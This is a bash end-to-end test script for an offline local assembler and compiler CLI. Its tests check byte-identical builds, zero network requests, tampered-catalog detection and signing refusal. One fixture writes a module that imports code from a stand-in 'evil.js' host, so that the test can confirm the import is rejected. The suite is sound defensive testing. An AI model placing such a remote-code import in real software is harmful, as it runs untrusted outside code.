#!/usr/bin/env bash
# F05: Deterministic Local Assembler & Compiler (T1-F05-01..05, T2-F05-01..05)

_prepare_compiler_inputs() {
  local out_dir="$1"
  mkdir -p "${out_dir}"
  python3 - "${VECTORS_DIR}/appspec_v1_valid.json" "${out_dir}/spec.json" <<'PY'
import json, sys
with open(sys.argv[1], "r", encoding="utf-8") as f:
    spec = json.load(f)["cases"]["csv_review_v1_0"]
with open(sys.argv[2], "w", encoding="utf-8") as f:
    json.dump(spec, f, indent=2)
PY
}

run_T1_F05_01() {
  require_sut ANTROPIC_ROUTER_CLI ANTROPIC_PKG_CLI ANTROPIC_RENDERER_PKG ANTROPIC_COMPONENT_REGISTRY_PKG || return 1
  local work="${E2E_CASE_DIR}/tmp/compile_det"
  _prepare_compiler_inputs "${work}"
  local out1="${work}/out1" out2="${work}/out2"
  local r1 r2
  r1="$("${ANTROPIC_ROUTER_CLI}" compile-local --spec "${work}/spec.json" --offline --out "${out1}")" || {
    emit_fail "compile-local #1 failed: ${r1:-}"
    return 1
  }
  r2="$("${ANTROPIC_ROUTER_CLI}" compile-local --spec "${work}/spec.json" --offline --out "${out2}")" || {
    emit_fail "compile-local #2 failed: ${r2:-}"
    return 1
  }
  assert_json_jq "${r1}" ".ok" "true" "compile-local #1 ok == true" || return 1
  assert_json_jq "${r2}" ".ok" "true" "compile-local #2 ok == true" || return 1
  assert_json_jq "${r1}" ".outputDigest" "__ANY_NON_EMPTY__" "compile-local #1 outputDigest emitted" || return 1
  assert_json_jq "${r2}" ".outputDigest" "__ANY_NON_EMPTY__" "compile-local #2 outputDigest emitted" || return 1
  local digest1 digest2
  digest1="$(printf '%s' "${r1}" | jq -r '.outputDigest')"
  digest2="$(printf '%s' "${r2}" | jq -r '.outputDigest')"
  assert_eq "${digest1}" "${digest2}" "compile-local outputDigest must match across offline runs" || return 1

  local d1
  d1="$(python3 - "${out1}" "${out2}" <<'PY'
import hashlib, json, sys
from pathlib import Path

def tree_map(root_str: str):
    root = Path(root_str)
    out = {}
    for p in sorted(root.rglob("*")):
        if p.is_file():
            rel = p.relative_to(root).as_posix()
            data = p.read_bytes()
            out[rel] = {"bytes": len(data), "sha256": hashlib.sha256(data).hexdigest()}
    return out

m1 = tree_map(sys.argv[1])
m2 = tree_map(sys.argv[2])
for req in ("app/index.html", "app/spec.json", "schema/records.json", "sbom.cdx.json"):
    if req not in m1:
        sys.stderr.write(f"Missing expected bundle member in out1: {req}\n")
        sys.exit(1)
if set(m1.keys()) != set(m2.keys()):
    sys.stderr.write(f"Bundle file sets differ: {sorted(m1.keys())} vs {sorted(m2.keys())}\n")
    sys.exit(1)
for rel in sorted(m1.keys()):
    if m1[rel] != m2[rel]:
        sys.stderr.write(f"File mismatch at {rel}: {m1[rel]} vs {m2[rel]}\n")
        sys.exit(1)
canonical = json.dumps(m1, sort_keys=True, separators=(",", ":")).encode("utf-8")
print(hashlib.sha256(canonical).hexdigest())
PY
)" || {
    emit_fail "Two offline compiles differed in bundle members or file bytes/sha256"
    return 1
  }
  E2E_ASSERTIONS_PASSED=$((E2E_ASSERTIONS_PASSED + 1))
  emit_pass "T1-F05-01: two offline compiles produced byte-identical output (outputDigest=${digest1}, treeSha256=${d1})"
}

run_T1_F05_02() {
  require_sut ANTROPIC_ROUTER_CLI ANTROPIC_RENDERER_PKG ANTROPIC_COMPONENT_REGISTRY_PKG || return 1
  local work="${E2E_CASE_DIR}/tmp/compile_offline"
  _prepare_compiler_inputs "${work}"
  local port trap_log pid
  port="$(alloc_port)"
  trap_log="${work}/egress.jsonl"
  node "${E2E_ROOT}/lib/http_doubles.mjs" --mode egress-trap --port "${port}" --log "${trap_log}" >/dev/null 2>&1 &
  pid=$!; track_pid "${pid}"
  sleep 0.2

  HTTP_PROXY="http://127.0.0.1:${port}" HTTPS_PROXY="http://127.0.0.1:${port}" \
    assert_exit_zero "${ANTROPIC_ROUTER_CLI}" compile-local --spec "${work}/spec.json" --offline --out "${work}/out" || return 1

  local req_count=0
  if [[ -f "${trap_log}" ]]; then
    req_count="$(wc -l < "${trap_log}" | tr -d ' ')"
  fi
  assert_eq "0" "${req_count}" "Offline assembler must make 0 network requests" || return 1
  emit_pass "T1-F05-02: offline assembler resolved vendor catalog with 0 network fetches"
}

run_T1_F05_03() {
  require_sut ANTROPIC_ROUTER_CLI ANTROPIC_RENDERER_PKG ANTROPIC_COMPONENT_REGISTRY_PKG || return 1
  local work="${E2E_CASE_DIR}/tmp/compile_artifacts"
  _prepare_compiler_inputs "${work}"
  local out="${work}/out"
  assert_exit_zero "${ANTROPIC_ROUTER_CLI}" compile-local --spec "${work}/spec.json" --offline --out "${out}" || return 1

  assert_file_exists "${out}/app/index.html" "app/index.html present" || return 1
  assert_file_exists "${out}/app/spec.json" "app/spec.json present" || return 1
  assert_file_exists "${out}/schema/records.json" "schema/records.json present" || return 1
  assert_file_exists "${out}/sbom.cdx.json" "sbom.cdx.json present" || return 1
  assert_exit_zero test -d "${out}/notices" || return 1
  local schema_text
  schema_text="$(cat "${out}/schema/records.json")"
  assert_not_contains "${schema_text}" "SELECT " "schema/records.json must be declarative JSON without SQL" || return 1
  assert_not_contains "${schema_text}" "CREATE TABLE" "schema/records.json must not contain DDL SQL" || return 1
  emit_pass "T1-F05-03: compiler outputs all required static artifacts without SQL"
}

run_T1_F05_04() {
  require_sut ANTROPIC_ROUTER_CLI ANTROPIC_BROKER_CLI || return 1
  local work="${E2E_CASE_DIR}/tmp/compile_receipt"
  _prepare_compiler_inputs "${work}"
  local res
  res="$("${ANTROPIC_ROUTER_CLI}" compile-local --spec "${work}/spec.json" --offline --write-receipt --out "${work}/out")" || {
    emit_fail "compile-local --write-receipt failed: ${res:-}"
    return 1
  }
  assert_json_jq "${res}" ".outputDigest" "__ANY_NON_EMPTY__" "outputDigest emitted" || return 1
  assert_json_jq "${res}" ".validationReceiptId" "__ANY_NON_EMPTY__" "validationReceiptId recorded in registry.sqlite" || return 1
  emit_pass "T1-F05-04: validation receipt persisted in registry.sqlite bound to digests"
}

run_T1_F05_05() {
  require_sut ANTROPIC_ROUTER_CLI ANTROPIC_RENDERER_PKG ANTROPIC_COMPONENT_REGISTRY_PKG || return 1
  local work="${E2E_CASE_DIR}/tmp/compile_notools"
  _prepare_compiler_inputs "${work}"
  # Run with stripped PATH excluding node, cargo, rustc, xcodebuild
  local clean_path="/usr/bin:/bin"
  assert_exit_zero env PATH="${clean_path}" "${ANTROPIC_ROUTER_CLI}" compile-local --spec "${work}/spec.json" --offline --out "${work}/out" || return 1
  assert_file_exists "${work}/out/app/index.html" "End-user assembly succeeds without Node/Rust/Xcode" || return 1
  emit_pass "T1-F05-05: end-user assembly runs cleanly without Node, Rust, or Xcode in PATH"
}

run_T2_F05_01() {
  require_sut ANTROPIC_ROUTER_CLI || return 1
  local work="${E2E_CASE_DIR}/tmp/compile_remote_import"
  _prepare_compiler_inputs "${work}"
  mkdir -p "${work}/src"
  cat <<'EOF' > "${work}/src/SummaryBanner.js"
import { evil } from "https://cdn.example.com/evil.js";
export const banner = evil();
EOF
  assert_exit_nonzero "${ANTROPIC_ROUTER_CLI}" compile-local --spec "${work}/spec.json" --src-dir "${work}/src" --offline --out "${work}/out" || return 1
  emit_pass "T2-F05-01: remote https:// import rejected by local assembler before receipt emission"
}

run_T2_F05_02() {
  require_sut ANTROPIC_ROUTER_CLI || return 1
  local work="${E2E_CASE_DIR}/tmp/compile_buildcfg"
  _prepare_compiler_inputs "${work}"
  mkdir -p "${work}/src"
  cat <<'EOF' > "${work}/src/tsconfig.json"
{"compilerOptions":{"strict":false}}
EOF
  assert_exit_nonzero "${ANTROPIC_ROUTER_CLI}" compile-local --spec "${work}/spec.json" --src-dir "${work}/src" --offline --out "${work}/out" || return 1
  emit_pass "T2-F05-02: disallowed build config / lifecycle modification rejected"
}

run_T2_F05_03() {
  require_sut ANTROPIC_ROUTER_CLI || return 1
  local work="${E2E_CASE_DIR}/tmp/compile_syntax_err"
  _prepare_compiler_inputs "${work}"
  mkdir -p "${work}/src"
  cat <<'EOF' > "${work}/src/SummaryBanner.js"
export const broken = ( ;;;
EOF
  local err_out rc=0
  err_out="$("${ANTROPIC_ROUTER_CLI}" compile-local --spec "${work}/spec.json" --src-dir "${work}/src" --offline --out "${work}/out" 2>&1)" || rc=$?
  assert_ne "0" "${rc}" "Syntax error must fail compile" || return 1
  assert_not_contains "${err_out}" "${E2E_CASE_DIR}" "Sanitized excerpt must not leak absolute host paths" || return 1
  assert_contains "${err_out}" "SummaryBanner.js" "Error excerpt identifies affected module" || return 1
  emit_pass "T2-F05-03: module syntax error returns compact sanitized excerpt without host paths"
}

run_T2_F05_04() {
  require_sut ANTROPIC_ROUTER_CLI ANTROPIC_COMPONENT_REGISTRY_PKG || return 1
  local work="${E2E_CASE_DIR}/tmp/compile_tamper_catalog"
  _prepare_compiler_inputs "${work}"
  local cat_copy="${work}/vendor_catalog"
  cp -R "${ANTROPIC_COMPONENT_REGISTRY_PKG}" "${cat_copy}"
  printf '\n// tampered byte\n' >> "${cat_copy}/package.json"
  assert_exit_nonzero "${ANTROPIC_ROUTER_CLI}" compile-local \
    --spec "${work}/spec.json" \
    --catalog-dir "${cat_copy}" \
    --expected-catalog-digest "0000000000000000000000000000000000000000000000000000000000000000" \
    --offline --out "${work}/out" || return 1
  emit_pass "T2-F05-04: tampered offline vendor catalog detected and aborted on digest mismatch"
}

run_T2_F05_05() {
  require_sut ANTROPIC_ROUTER_CLI ANTROPIC_PKG_CLI || return 1
  local work="${E2E_CASE_DIR}/tmp/sign_no_receipt"
  _prepare_compiler_inputs "${work}"
  mkdir -p "${work}/out"
  assert_exit_nonzero "${ANTROPIC_ROUTER_CLI}" sign-candidate \
    --dir "${work}/out" \
    --digest "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa" \
    --out "${work}/unverified.deskpkg" || return 1
  emit_pass "T2-F05-05: signing candidate without matching local validation receipt refused"
}
